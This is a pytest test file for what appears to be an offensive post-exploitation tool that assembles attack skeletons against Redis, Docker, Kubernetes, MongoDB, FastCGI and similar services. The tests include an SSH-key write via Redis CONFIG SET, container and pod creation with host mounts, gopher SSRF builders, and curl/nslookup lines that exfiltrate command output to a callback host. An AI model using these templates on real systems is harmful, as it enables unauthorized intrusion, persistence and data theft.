"""Core data, pipeline, recommender, encoder and YAML overlay tests."""
from __future__ import annotations

from pathlib import Path

import pytest

from postexp_tui.assumptions import assumption_conflict
from postexp_tui.config_loader import load_registry
from postexp_tui.constants import ECHO_MODES, STAGES
from postexp_tui.encoders import (
    apply_operation, base64_decode, base64_encode, json_format, json_minify,
    url_decode, url_encode,
)
from postexp_tui.pipeline import Pipeline, compose_preview, remove_block
from postexp_tui.placeholders import (
    find_placeholder_names, fuzzy_match, ordered_placeholder_spans,
)
from postexp_tui.protocol_builder import gopher_skeleton, http_request_skeleton, resp_skeleton
from postexp_tui.recommender import Recommender


# ---------------------------------------------------------------------------
# Inventory
# ---------------------------------------------------------------------------
def test_service_and_preset_inventory(builtin_registry):
    r = builtin_registry
    assert len(r.services) == 15
    for sid in (
        "redis", "memcached", "mongodb", "elasticsearch", "fastcgi", "docker_api",
        "kubernetes", "jenkins", "zabbix", "consul", "etcd", "rabbitmq", "solr",
        "couchdb", "generic",
    ):
        assert sid in r.services
    assert len(r.vectors_for("redis")) >= 40
    other = sum(len(r.vectors_for(sid)) for sid in r.services if sid != "redis")
    assert other >= 40
    assert len(r.echoes) >= 9
    assert len(r.echoes) + len(r.poststage) >= 25
    assert len(r.templates) >= 50
    assert len(r.strategies) >= 15
    assert len(r.assumptions) >= 20
    assert len(set(r.vectors)) == len(r.vectors)
    assert len(set(r.templates)) == len(r.templates)


def test_every_profile_exposes_required_interface_and_valid_ids(builtin_registry):
    r = builtin_registry
    for service in r.services.values():
        assert isinstance(service.id, str) and service.id
        assert isinstance(service.name, str) and service.name
        assert isinstance(service.default_port, int)
        assert isinstance(service.auth_modes, list) and service.auth_modes
        assert isinstance(service.probe_skeletons(), list)
        for getter in (service.command_exec_vectors, service.write_file_vectors, service.persistence_vectors):
            ids = getter()
            assert isinstance(ids, list)
            for vector_id in ids:
                assert vector_id in r.vectors, f"{service.id} references unknown vector {vector_id}"
        assert isinstance(service.version_notes(), str) and service.version_notes()
        assert isinstance(service.prerequisites(), list) and service.prerequisites()
        assert isinstance(service.limitations(), str) and service.limitations()
        assert isinstance(service.sandbox_notes(), str) and service.sandbox_notes()
        assert isinstance(service.keyword_blacklist(), list)
        assert service.version_matrix(), f"{service.id} has no version rows"
        for note in service.version_matrix():
            assert note.service_scope and note.feature and note.version_range and note.risk_note


def test_all_strategies_resolve_in_order(builtin_registry):
    r = builtin_registry
    for strategy in r.strategies.values():
        assert strategy.steps, strategy.id
        for step in strategy.steps:
            assert r.resolve(step) is not None, f"{strategy.id} -> {step}"
    probe = r.strategies["strategy-redis-basic-probe"]
    assert probe.steps == ("redis-info", "redis-config-get-all", "redis-module-list")
    ssh = r.strategies["strategy-redis-write-ssh"]
    assert ssh.steps == ("redis-write-ssh",)
    echo_chain = r.strategies["strategy-echo-chain"]
    assert echo_chain.steps == ("echo-direct", "echo-write-file", "echo-http-callback")


# ---------------------------------------------------------------------------
# Acceptance-critical skeletons
# ---------------------------------------------------------------------------
def test_required_skeletons_and_metadata(builtin_registry):
    r = builtin_registry
    v = r.vectors

    assert v["redis-info"].skeleton == "INFO"
    assert v["redis-config-get"].skeleton == "CONFIG GET {PARAM}"
    assert v["redis-config-get-all"].skeleton == "CONFIG GET *"
    assert v["redis-module-list"].skeleton == "MODULE LIST"
    assert v["redis-acl-list"].skeleton == "ACL LIST"
    assert v["redis-eval"].skeleton == 'EVAL "{LUA_CODE}" {NUMKEYS} {KEYS} {ARGS}'

    ssh = v["redis-write-ssh"]
    assert ssh.skeleton.splitlines() == [
        "CONFIG SET dir {SSH_DIR}",
        "CONFIG SET dbfilename authorized_keys",
        'SET {KEY} "{PUBKEY}"',
        "SAVE",
    ]
    assert ssh.placeholder_names == ("SSH_DIR", "PUBKEY", "KEY")
    spans = ordered_placeholder_spans(ssh.skeleton, ssh.placeholder_names)
    assert [s.name for s in spans] == ["SSH_DIR", "PUBKEY", "KEY"]

    replica = v["redis-replicaof"]
    assert replica.skeleton == "REPLICAOF {HOST} {PORT}"
    assert any("目标可出站连接" in p for p in replica.prerequisites)
    assert "不构造完整恶意主节点" in replica.risk_note

    assert v["mongo-eval"].skeleton == 'db.eval("{JS_CODE}")'
    assert "3.x 及以下" in v["mongo-eval"].version_notes
    assert "4.x+ 默认禁用" in v["mongo-eval"].version_notes
    assert v["mongo-version"].skeleton == "db.version()"
    assert v["mongo-list-dbs"].skeleton == "db.adminCommand({listDatabases:1})"

    es = v["es-script-fields"]
    assert es.skeleton == '{"script_fields":{"{NAME}":{"script":{"source":"{SCRIPT}"}}}}'
    assert find_placeholder_names(es.skeleton) == ["NAME", "SCRIPT"]
    assert "Painless" in v["es-painless-sandbox"].description
    assert v["es-painless-sandbox"].note_only

    assert v["fcgi-auto-prepend"].skeleton == "PHP_VALUE: auto_prepend_file={FILE_PATH}"
    assert "不构造完整 gopher 利用链" in v["fcgi-gopher-note"].description

    docker_create = v["docker-create"]
    assert docker_create.skeleton.startswith("POST /containers/create")
    assert '"Image":"{IMAGE}"' in docker_create.skeleton
    assert '"Cmd":["{CMD}"]' in docker_create.skeleton
    assert '"Binds":["{MOUNT}"]' in docker_create.skeleton
    assert "挂载" in v["docker-mount-note"].description and "权限" in v["docker-mount-note"].description

    assert v["k8s-pod-create"].skeleton.startswith("POST /api/v1/namespaces/{NS}/pods")
    assert v["k8s-pod-create"].placeholder_names == ("NS", "POD", "IMAGE", "CMD", "MOUNT")
    assert v["couchdb-replicator"].requires_egress is True


def test_wiki_vectors_are_knowledge_only(builtin_registry):
    r = builtin_registry
    for vid in (
        "redis-monitor-note", "redis-lua-sandbox-note", "redis-lua-cjson-note",
        "redis-write-rdb-note", "redis-write-dbfilename-note", "redis-write-protected-mode",
        "redis-module-load-note", "redis-rogue-note", "redis-debug-note", "redis-acl-persist-note",
        "memcached-write-note", "mongo-functions-note", "es-painless-sandbox", "es-groovy-note",
        "es-log4j-note", "fcgi-gopher-note", "docker-mount-note", "k8s-sa-token-note",
        "jenkins-groovy-note", "zabbix-item-note",
    ):
        vector = r.vectors[vid]
        assert vector.note_only is True
        assert vector.skeleton == ""
        assert vector.description
        assert vector.risk_note


# ---------------------------------------------------------------------------
# Pipeline and placeholders
# ---------------------------------------------------------------------------
def test_pipeline_trace_and_middle_removal(builtin_registry):
    r = builtin_registry
    p = Pipeline()
    steps = [r.vectors["redis-info"], r.vectors["redis-config-get-all"], r.vectors["redis-module-list"]]
    result = p.trace("", steps)
    assert result.output == "INFO\nCONFIG GET *\nMODULE LIST"
    assert result.traces[0].snapshot == "INFO"
    assert result.traces[1].snapshot == "INFO\nCONFIG GET *"
    assert result.traces[2].snapshot == result.output
    assert result.preview == result.output

    # Explicit removal keeps intermediate trace recomputation predictable.
    after_remove, remaining = p.remove_step("", steps, 1)
    assert [s.id for s in remaining] == ["redis-info", "redis-module-list"]
    assert after_remove.output == "INFO\nMODULE LIST"
    assert after_remove.traces[1].snapshot == "INFO\nMODULE LIST"

    new_text, found = remove_block(result.output, "CONFIG GET *", hint_offset=10)
    assert found
    assert new_text == "INFO\nMODULE LIST"

    redo = p.recompute_from("INFO", ["CONFIG GET *", "MODULE LIST"], start_index=1)
    assert redo.output == "INFO\nMODULE LIST"


def test_pipeline_trace_with_echo(builtin_registry):
    r = builtin_registry
    p = Pipeline()
    echo = r.echo_layer_text("write_file")
    result = p.trace("", [r.vectors["redis-info"], r.vectors["redis-config-get-all"]], echo)
    assert result.output == "INFO\nCONFIG GET *"
    assert echo == "{CMD} > {FILE_PATH}"
    assert result.preview.endswith("{CMD} > {FILE_PATH}")
    assert result.traces[0].snapshot == "INFO\n\n{CMD} > {FILE_PATH}"


def test_placeholder_order_helpers():
    text = 'CONFIG SET dir {SSH_DIR}\nSET {KEY} "{PUBKEY}"'
    spans = ordered_placeholder_spans(text, ["SSH_DIR", "PUBKEY", "KEY"])
    assert [s.name for s in spans] == ["SSH_DIR", "PUBKEY", "KEY"]
    assert [s.token for s in spans] == ["{SSH_DIR}", "{PUBKEY}", "{KEY}"]
    assert fuzzy_match("rds ssh", "redis-write-ssh") is True
    assert fuzzy_match("mongo eval", "mongo-eval") is True
    assert fuzzy_match("zzz", "redis-info") is False


# ---------------------------------------------------------------------------
# Recommender and assumptions
# ---------------------------------------------------------------------------
def test_assumption_conflict_rules(builtin_registry):
    r = builtin_registry
    a = r.assumptions
    assert assumption_conflict(r.vectors["redis-write-ssh"], a["config-command-disabled"])
    assert assumption_conflict(r.vectors["redis-eval"], a["eval-disabled"])
    assert assumption_conflict(r.vectors["redis-module-load"], a["module-disabled"])
    assert assumption_conflict(r.vectors["redis-replicaof"], a["slaveof-disabled"])
    assert assumption_conflict(r.vectors["redis-eval"], a["config-command-disabled"]) is False
    assert assumption_conflict(r.echoes["echo-http-callback"], a["egress-limited"])
    assert assumption_conflict(r.echoes["echo-dns-callback"], a["egress-limited"])
    assert assumption_conflict(r.echoes["echo-write-file"], a["egress-limited"]) is False
    assert a["protected-mode-on"].caveat_only
    # service-specific Redis assumptions must not affect other services
    assert assumption_conflict(r.vectors["solr-config"], a["config-command-disabled"]) is False


def test_recommender_config_disabled_alternatives(builtin_registry):
    r = builtin_registry
    rec = Recommender(r)
    report = rec.report("redis", "write", "direct", ["config-command-disabled"],
                        [r.vectors["redis-write-ssh"]])
    assert any("CONFIG 被禁用时该向量不可用" in m for m in report.applied_conflicts)
    assert any("CONFIG 被禁用时该向量不可用" in m for m in report.warnings)
    applicable_ids = [item.preset.id for item in report.applicable_vectors]
    for required in ("redis-eval", "redis-replicaof", "redis-module-load", "redis-module-list"):
        assert required in applicable_ids, required
    assert "redis-write-ssh" in [item.preset.id for item in report.conflicting_vectors]
    # Alternatives that were boosted should rank near the top and be marked so.
    top = [item.preset.id for item in report.applicable_vectors[:8]]
    assert any(x in top for x in ("redis-eval", "redis-module-load", "redis-replicaof"))
    evaluated = next(item for item in report.applicable_vectors if item.preset.id == "redis-eval")
    assert any("适用假设" in reason for reason in evaluated.reasons)


def test_recommender_egress_limited_echo_ranking(builtin_registry):
    r = builtin_registry
    rec = Recommender(r)
    report = rec.report("redis", "probe", "oob", ["egress-limited"])
    applicable = [item.preset.id for item in report.applicable_echoes]
    conflicting = [item.preset.id for item in report.conflicting_echoes]
    assert "echo-write-file" in applicable
    assert "echo-direct" in applicable
    assert "echo-http-callback" in conflicting
    assert "echo-dns-callback" in conflicting
    # direct and write-file are high in the ordered recommendation output
    ids_in_order = [item.preset.id for item in report.echoes if item.applicable]
    assert ids_in_order.index("echo-write-file") < ids_in_order.index("echo-sleep")
    assert ids_in_order.index("echo-direct") < ids_in_order.index("echo-sleep")
    # echo layer itself conflicts when current echo mode is oob under egress limit
    assert any("echo-http-callback" in m for m in report.echo_conflicts)
    assert any("echo-dns-callback" in m for m in report.echo_conflicts)


def test_echo_layers_and_modes(builtin_registry):
    r = builtin_registry
    assert r.echo_layer_text("direct") == ""
    assert r.echo_layer_text("none") == ""
    assert r.echo_layer_text("write_file") == "{CMD} > {FILE_PATH}"
    oob = r.echo_layer_text("oob")
    assert "curl http://{CALLBACK}/?d=$(cmd)" in oob
    assert "nslookup $(cmd).{CALLBACK}" in oob
    assert "{CALLBACK}" in oob
    blind = r.echo_layer_text("blind")
    assert "sleep {SECONDS}" in blind
    assert "ping -c {N} 127.0.0.1" in blind
    for preset in r.echoes.values():
        assert preset.mode in ECHO_MODES
        assert preset.stage in STAGES


# ---------------------------------------------------------------------------
# Encoders / protocol builders
# ---------------------------------------------------------------------------
def test_local_encoders_and_protocol_builders():
    assert url_encode("a b{c}", 1) == "a%20b%7Bc%7D"
    assert url_encode("a b", 2) == "a%2520b"
    assert url_decode("a%2520b%7Bc%7D", 2) == "a b{c}"
    assert base64_encode("你好") == "5L2g5aW9"
    assert base64_decode("5L2g5aW9") == "你好"

    raw = '{"b":1,"a":[2,3]}'
    formatted = json_format(raw)
    assert '\n  "b": 1,' in formatted
    assert json_minify(formatted) == raw
    assert json_format('{"text":"x"}')

    resp = resp_skeleton('SET {KEY} "{VALUE}"')
    assert resp.startswith("*3\\r\\n$3\\r\\nSET\\r\\n")
    assert "$5\\r\\n{KEY}\\r\\n" in resp
    assert resp.endswith("\\r\\n")

    gopher = gopher_skeleton('SET {KEY} "{VALUE}"')
    assert gopher.splitlines()[0] == "gopher://{HOST}:{PORT}/_{RESP}"
    assert "URL 编码示意" in gopher

    http = http_request_skeleton("POST /containers/create\nContent-Type: application/json\n\n{\"Image\":\"{IMAGE}\"}")
    assert http.startswith("POST /containers/create HTTP/1.1\nHost: {HOST}")
    assert "Content-Type: application/json" in http
    assert http.endswith('{"Image":"{IMAGE}"}')
    assert http_request_skeleton("GET /_cluster/health").startswith("GET /_cluster/health HTTP/1.1")

    # apply_operation is the single UI-facing dispatch and raises clean errors
    assert apply_operation("base64_encode", "abc") == "YWJj"
    with pytest.raises(ValueError):
        apply_operation("json_format", "{bad json")
    with pytest.raises(ValueError):
        apply_operation("nope", "x")


# ---------------------------------------------------------------------------
# YAML overlays
# ---------------------------------------------------------------------------
USER_SERVICES = """services:
  - id: custom_mq
    name: 自定义消息服务
    default_port: 12345
    auth_modes: [无认证, 凭据占位]
    probe_skeletons: ["PING"]
    command_exec_vectors: ["custom-mq-run"]
    write_file_vectors: []
    persistence_vectors: []
    version_notes: 自定义测试版本说明
    prerequisites: [仅测试授权环境]
    limitations: 自定义测试限制
    sandbox_notes: 自定义测试沙箱
    keyword_blacklist: [cmd]
    version_matrix:
      - feature: 自定义探测
        version_range: 1.x
        prerequisites: [测试]
        risk_note: 仅测试
"""

USER_VECTORS = """vectors:
  - id: custom-redis-memory-stats
    name: 自定义 MEMORY STATS
    service: redis
    stage: probe
    category: 自定义
    skeleton: |
      MEMORY STATS
    description: 用户新增向量；仅骨架。
    prerequisites:
      - Redis 4.0+
    version_notes: MEMORY STATS 4.0+
    risk_note: 只读骨架
    placeholder_names: []
    applicable_when: [config-command-disabled]
  - id: redis-info
    name: INFO（用户覆盖）
    skeleton: INFO
    description: 覆盖后的说明。
  - id: custom-mq-run
    name: 自定义执行骨架
    service: custom_mq
    stage: command
    skeleton: "RUN {CMD}"
    description: 自定义服务命令骨架
    prerequisites: [仅测试]
"""

USER_TEMPLATES = """templates:
  - id: tpl-custom-redis-latency
    name: Redis · LATENCY LATEST
    service: redis
    stage: probe
    skeleton: LATENCY LATEST
    description: 自定义模板
"""

USER_STRATEGIES = """strategies:
  - id: strategy-custom-redis-test
    name: 自定义 Redis 探测链
    description: memory stats + 自定义模板
    service_scope: redis
    stage: probe
    steps: [custom-redis-memory-stats, tpl-custom-redis-latency]
    note: 仅测试
"""


def test_user_overlay_appends_and_overrides(tmp_path: Path):
    user_dir = tmp_path / "user"
    user_dir.mkdir()
    (user_dir / "services.yaml").write_text(USER_SERVICES, encoding="utf-8")
    (user_dir / "vectors.yaml").write_text(USER_VECTORS, encoding="utf-8")
    (user_dir / "templates.yaml").write_text(USER_TEMPLATES, encoding="utf-8")
    (user_dir / "strategies.yaml").write_text(USER_STRATEGIES, encoding="utf-8")

    r = load_registry(project_dir=tmp_path / "noproject", user_dir=user_dir, use_package_presets=False)
    assert r.load_warnings == []
    assert "custom_mq" in r.services
    assert r.services["custom_mq"].probe_skeletons() == ["PING"]
    assert r.services["custom_mq"].version_matrix()[0].feature == "自定义探测"

    custom = r.vectors["custom-redis-memory-stats"]
    assert custom.skeleton == "MEMORY STATS"
    assert custom.service_scope == "redis"
    assert "custom-redis-memory-stats" in [v.id for v in r.vectors_for("redis", "probe")]
    assert r.vectors["custom-mq-run"].service_scope == "custom_mq"

    # Same id overrides, preserves unmentioned fields like prerequisites.
    overridden = r.vectors["redis-info"]
    assert overridden.name == "INFO（用户覆盖）"
    assert overridden.description == "覆盖后的说明。"
    assert overridden.prerequisites  # kept from the built-in object

    assert r.templates["tpl-custom-redis-latency"].skeleton == "LATENCY LATEST"
    assert "tpl-custom-redis-latency" in [t.id for t in r.templates_for_completion("redis", "probe")]
    strategy = r.strategies["strategy-custom-redis-test"]
    assert strategy.steps == ("custom-redis-memory-stats", "tpl-custom-redis-latency")
    assert [r.resolve(step).id for step in strategy.steps] == list(strategy.steps)

    # New vectors are visible to the recommender and search immediately.
    report = Recommender(r).report("redis", "probe", "direct", ["config-command-disabled"])
    custom_rec = next(rec for rec in report.alternatives if rec.preset.id == "custom-redis-memory-stats")
    assert custom_rec.applicable
    assert any("适用假设" in reason for reason in custom_rec.reasons)
    assert r.search_vectors("custom memory")[0].id == "custom-redis-memory-stats"


def test_bad_overlay_entries_warn_without_crashing(tmp_path: Path):
    user_dir = tmp_path / "bad"
    user_dir.mkdir()
    (user_dir / "vectors.yaml").write_text(
        "vectors:\n"
        "  - id: bad-stage\n"
        "    name: Bad\n"
        "    service: redis\n"
        "    stage: not-a-stage\n"
        "    skeleton: X\n"
        "  - id: orphan\n"
        "    name: Orphan\n"
        "    service: missing_service\n"
        "    stage: probe\n"
        "    skeleton: Y\n"
        "  - name: No Id\n"
        "    skeleton: Z\n",
        encoding="utf-8",
    )
    (user_dir / "strategies.yaml").write_text(
        "strategies:\n"
        "  - id: strategy-broken\n"
        "    name: Broken\n"
        "    steps: [redis-info, does-not-exist]\n",
        encoding="utf-8",
    )
    r = load_registry(project_dir=tmp_path / "noproject", user_dir=user_dir, use_package_presets=False)
    assert "bad-stage" not in r.vectors
    assert "orphan" not in r.vectors
    assert "strategy-broken" not in r.strategies
    assert len(r.load_warnings) >= 3
    # Built-in registry is intact and usable.
    assert "redis-info" in r.vectors
    assert r.vectors["redis-info"].name == "INFO 全量信息"


def test_yaml_subset_features():
    from postexp_tui.yaml_lite import loads

    doc = loads(
        """
        # comment
        items:
          - id: one
            name: "hello: world"
            flags: [a, b, "c, d"]
            block: |-
              line1
              line2
          - plain
        nested:
          key: value
        """
    )
    assert doc["items"][0]["id"] == "one"
    assert doc["items"][0]["name"] == "hello: world"
    assert doc["items"][0]["flags"] == ["a", "b", "c, d"]
    assert doc["items"][0]["block"] == "line1\nline2"
    assert doc["items"][1] == "plain"
    assert doc["nested"]["key"] == "value"
    # JSON is accepted as YAML
    assert loads('{"vectors": [{"id": "x"}]}') == {"vectors": [{"id": "x"}]}


def test_cli_listing_offline(tmp_path: Path, capsys):
    from postexp_tui.cli import main

    code = main([
        "--list-services", "--project-dir", str(tmp_path / "noproject"),
        "--user-dir", str(tmp_path / "nouser"),
    ])
    assert code == 0
    out = capsys.readouterr().out
    assert "redis" in out and "mongodb" in out and "docker_api" in out
    assert len([line for line in out.splitlines() if line and not line.startswith("id\t")]) == 15

    code = main([
        "--list-vectors", "redis", "--project-dir", str(tmp_path / "noproject"),
        "--user-dir", str(tmp_path / "nouser"),
    ])
    assert code == 0
    out = capsys.readouterr().out
    assert "redis-eval" in out and "redis-write-ssh" in out
